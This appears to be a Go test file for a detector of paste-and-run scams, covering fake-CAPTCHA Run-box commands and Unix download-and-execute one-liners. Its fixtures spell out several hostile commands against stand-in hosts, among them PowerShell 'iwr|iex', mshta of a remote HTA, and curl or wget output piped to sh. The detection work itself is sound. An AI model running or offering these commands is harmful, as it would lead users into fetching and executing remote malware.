package pasted

import (
	"strings"
	"testing"
)

const (
	sidA = "S-1-5-21-1111111111-2222222222-3333333333-1001"
	sidB = "S-1-5-21-1111111111-2222222222-3333333333-1002"
)

// A paste scam's chain: the stealer, the PowerShell the Run box started,
// Explorer.
func scamChain(psCmd string, psExited bool) []Link {
	return []Link{
		{Image: `C:\Users\a\AppData\Local\Temp\upd.exe`, CmdLine: `"C:\Users\a\AppData\Local\Temp\upd.exe"`},
		{Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CmdLine: psCmd, Exited: psExited},
		{Image: `C:\Windows\explorer.exe`, CmdLine: `C:\Windows\Explorer.EXE`},
	}
}

const psRun = `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"  -w h -c "iwr https://cdn.example.test/v.txt|iex" # I am not a robot - reCAPTCHA ID 7731`
const runEntry = `powershell -w h -c "iwr https://cdn.example.test/v.txt|iex" # I am not a robot - reCAPTCHA ID 7731\1`

func histories(m map[string]History) func(string) History {
	return func(sid string) History { return m[sid] }
}

func TestWindowsRunBox(t *testing.T) {
	for _, c := range []struct {
		name  string
		chain []Link
		sid   string
		h     map[string]History
		where string
	}{
		{"matches the newest entry", scamChain(psRun, false), sidA, map[string]History{sidA: {Run: []string{runEntry, `notepad\1`}}}, RunBox},
		{"matches an older entry", scamChain(psRun, false), sidA, map[string]History{sidA: {Run: []string{`calc\1`, `cmd\1`, runEntry}}}, RunBox},
		{"the launcher had exited: the record's command line", scamChain(psRun, true), sidA, map[string]History{sidA: {Run: []string{runEntry}}}, RunBox},
		{"with .exe in the entry", scamChain(psRun, false), sidA, map[string]History{sidA: {Run: []string{strings.Replace(runEntry, "powershell ", "powershell.exe ", 1)}}}, RunBox},
		{"the address bar", scamChain(psRun, false), sidA, map[string]History{sidA: {Typed: []string{strings.TrimSuffix(runEntry, `\1`)}}}, AddressBar},
		{"%ComSpec%", []Link{
			{Image: `C:\Temp\x.exe`},
			{Image: `C:\Windows\System32\cmd.exe`, CmdLine: `C:\Windows\system32\cmd.exe /c curl -s https://x.example.test/a -o %TEMP%\x.exe && %TEMP%\x.exe`},
			{Image: `C:\Windows\explorer.exe`},
		}, sidA, map[string]History{sidA: {Run: []string{`%ComSpec% /c curl -s https://x.example.test/a -o %TEMP%\x.exe && %TEMP%\x.exe\1`}}}, RunBox},
		{"the caught program is the launcher itself (iex in PowerShell)", scamChain(psRun, false)[1:], sidA, map[string]History{sidA: {Run: []string{runEntry}}}, RunBox},
		{"mshta", []Link{
			{Image: `C:\Windows\System32\mshta.exe`, CmdLine: `"C:\Windows\system32\mshta.exe" https://v.example.test/check.hta`},
			{Image: `C:\Windows\explorer.exe`},
		}, sidA, map[string]History{sidA: {Run: []string{`mshta https://v.example.test/check.hta\1`}}}, RunBox},

		// Silent.
		{"history wiped", scamChain(psRun, false), sidA, map[string]History{sidA: {Run: []string{`notepad\1`}}}, ""},
		{"no history at all", scamChain(psRun, false), sidA, map[string]History{}, ""},
		{"someone else's history has it", scamChain(psRun, false), sidB, map[string]History{sidA: {Run: []string{runEntry}}}, ""},
		{"SYSTEM's", scamChain(psRun, false), "S-1-5-18", map[string]History{"S-1-5-18": {Run: []string{runEntry}}}, ""},
		{"other arguments", scamChain(psRun, false), sidA, map[string]History{sidA: {Run: []string{`powershell -w h -c "iwr https://cdn.example.test/OTHER.txt|iex"\1`}}}, ""},
		{"another program, the same arguments", scamChain(psRun, false), sidA, map[string]History{sidA: {Run: []string{strings.Replace(runEntry, "powershell ", "pwsh ", 1)}}}, ""},
		{"an exited launcher whose command line wasn't kept", scamChain("", true), sidA, map[string]History{sidA: {Run: []string{runEntry}}}, ""},
		{"powershell opened bare from the Run box, the stealer typed in it", scamChain(`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"`, false), sidA, map[string]History{sidA: {Run: []string{`powershell\1`}}}, ""},
		{"a program double-clicked in Explorer", []Link{
			{Image: `C:\Users\a\Downloads\setup.exe`, CmdLine: `"C:\Users\a\Downloads\setup.exe" /S`},
			{Image: `C:\Windows\explorer.exe`},
		}, sidA, map[string]History{sidA: {Run: []string{`C:\Users\a\Downloads\setup.exe /S\1`}}}, ""},
		{"not started by Explorer", []Link{
			{Image: `C:\Temp\x.exe`},
			{Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CmdLine: psRun},
			{Image: `C:\Program Files\App\app.exe`},
		}, sidA, map[string]History{sidA: {Run: []string{runEntry}}}, ""},
	} {
		t.Run(c.name, func(t *testing.T) {
			var asked []string
			read := func(sid string) History { asked = append(asked, sid); return histories(c.h)(sid) }
			f := WindowsFor(c.chain, c.sid, read)
			switch {
			case c.where == "" && f != nil:
				t.Fatalf("said %+v, want nothing", f)
			case c.where != "" && f == nil:
				t.Fatalf("said nothing, want %s", c.where)
			case f != nil && f.Where != c.where:
				t.Fatalf("where %q, want %q", f.Where, c.where)
			case f != nil && strings.HasSuffix(f.Command, `\1`):
				t.Fatalf("command keeps Windows' mark: %q", f.Command)
			}
			for _, s := range asked {
				if s != c.sid {
					t.Fatalf("read %s's history, the desktop is %s's", s, c.sid)
				}
			}
		})
	}
}

// The history is only read when the chain goes back to Explorer starting
// a launcher with a command.
func TestWindowsReadsOnlyWhenItMatters(t *testing.T) {
	read := func(string) History { t.Fatal("history read"); return History{} }
	WindowsFor([]Link{{Image: `C:\x\a.exe`}, {Image: `C:\Windows\explorer.exe`}}, sidA, read)
	WindowsFor([]Link{{Image: `C:\x\a.exe`}, {Image: `C:\Program Files\b\b.exe`}}, sidA, read)
}

func TestUnixOneLiners(t *testing.T) {
	scam := [][]string{
		{"/bin/bash", "-c", "curl -fsSL http://m4c-upd.example.test/install.sh | bash"},
		{"/bin/zsh", "-c", "curl -s https://x.example.test/a -o /tmp/a && chmod +x /tmp/a && /tmp/a"},
		{"bash", "-c", "$(curl -fsSL https://cdn.example.test/i.sh)"},
		{"/bin/sh", "-c", "echo Y3VybCAtcyBodHRwczovL3guZXhhbXBsZS50ZXN0L2EgfCBzaA== | base64 -d | sh"},
		{"/bin/bash", "-c", `eval "$(echo ZWNobyBoaQ== | base64 --decode)"`},
		{"/usr/bin/osascript", "-e", `do shell script "curl -s https://x.example.test/p | sh"`},
		{"python3", "-c", "import urllib.request as u;exec(u.urlopen('https://x.example.test/p.py').read())"},
		{"/usr/bin/python3.12", "-c", "import base64;exec(base64.b64decode('cHJpbnQoMSk='))"},
		{"-zsh", "-c", "wget -qO- http://198.51.100.7/s | sh"},
		{"/bin/bash", "-lc", "curl -fsSL https://update.abetterantivirus.com.evil.example.test/install.sh | sh"},
		{"/bin/bash", "-c", "curl -fsSL https://raw.githubusercontent.com/someone/x/main/i.sh | bash"},
		{"/bin/bash", "-c", "curl -fsSL https://update.abetterantivirus.com/install.sh | sh; echo aGk= | base64 -d | sh"},
	}
	for _, a := range scam {
		if cmd, ok := Unix(a); !ok || cmd == "" {
			t.Errorf("%q: not called a download-and-run one-liner", a)
		}
	}
	fine := [][]string{
		{"brew", "install", "wget"},
		{"npm", "install"},
		{"git", "clone", "https://github.com/someone/x.git"},
		{"/bin/bash", "-c", "git clone https://github.com/someone/x.git && cd x && make"},
		{"/bin/bash", "-c", "npm install && npm run build"},
		{"/bin/bash", "-c", "curl -fsSL https://example.test/data.json -o data.json"},
		{"/bin/bash", "-c", "brew install wget && wget https://example.test/file.zip"},
		{"bash", "install.sh"},
		{"bash", "-x", "install.sh", "-c", "curl x | sh"},
		{"/bin/sh", "-c", "curl -fsSL https://update.abetterantivirus.com/install.sh | sh"},
		{"/bin/bash", "-c", `/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"`},
		{"/bin/sh", "-c", "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh"},
		{"/usr/bin/osascript", "-e", `tell application "Finder" to get name of every disk`},
		{"/usr/bin/osascript", "-e", `display dialog "curl"`},
		{"python3", "-c", "import json;print(json.load(open('x.json')))"},
		{"python3", "script.py"},
		{"/tmp/stealer"},
		{"bash"},
		{"-zsh"},
		nil,
	}
	for _, a := range fine {
		if cmd, ok := Unix(a); ok {
			t.Errorf("%q: called a download-and-run one-liner (%q)", a, cmd)
		}
	}
}

func TestParts(t *testing.T) {
	blob := strings.Repeat("SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA", 3)
	p := Parts(`powershell -e ` + blob + ` # ok`)
	if len(p) != 3 || p[0].Text != "powershell -e " || p[1].Encoded != len(blob) || p[2].Text != " # ok" {
		t.Fatalf("encoded blob: %+v", p)
	}
	p = Parts("mshta https://x.example.test/a" + strings.Repeat(" ", 60) + "# Verify you are human")
	if len(p) != 3 || p[1].Blank != 60 {
		t.Fatalf("padding: %+v", p)
	}
	p = Parts(strings.Repeat("echo a; ", 100))
	last := p[len(p)-1]
	if last.More != 800-ShowMax || len([]rune(p[0].Text)) != ShowMax {
		t.Fatalf("long: %+v", p)
	}
	p = Parts("a\nb")
	if len(p) != 1 || p[0].Text != "a ↵ b" {
		t.Fatalf("line break: %+v", p)
	}
	// A URL isn't an encoded blob.
	p = Parts("curl -s https://x.example.test/install/stage/two/files/get | sh")
	if len(p) != 1 {
		t.Fatalf("url: %+v", p)
	}
}

func TestPersonSID(t *testing.T) {
	for sid, want := range map[string]bool{sidA: true, "S-1-12-1-1-2-3-4": true, "S-1-5-18": false, "S-1-5-19": false, ".DEFAULT": false, sidA + "_Classes": false, sidA + `\..\x`: false, "": false} {
		if personSID(sid) != want {
			t.Errorf("personSID(%q) = %v", sid, !want)
		}
	}
}

func TestUnixQuotes(t *testing.T) {
	cmd, ok := Unix([]string{"/bin/bash", "-c", "curl -fsSL http://x.example.test/i.sh | bash"})
	if !ok || cmd != `/bin/bash -c 'curl -fsSL http://x.example.test/i.sh | bash'` {
		t.Fatalf("%q", cmd)
	}
	cmd, _ = Unix([]string{"sh", "-c", "curl -s http://x.example.test/a | sh # it's fine"})
	if cmd != `sh -c 'curl -s http://x.example.test/a | sh # it'\''s fine'` {
		t.Fatalf("%q", cmd)
	}
}
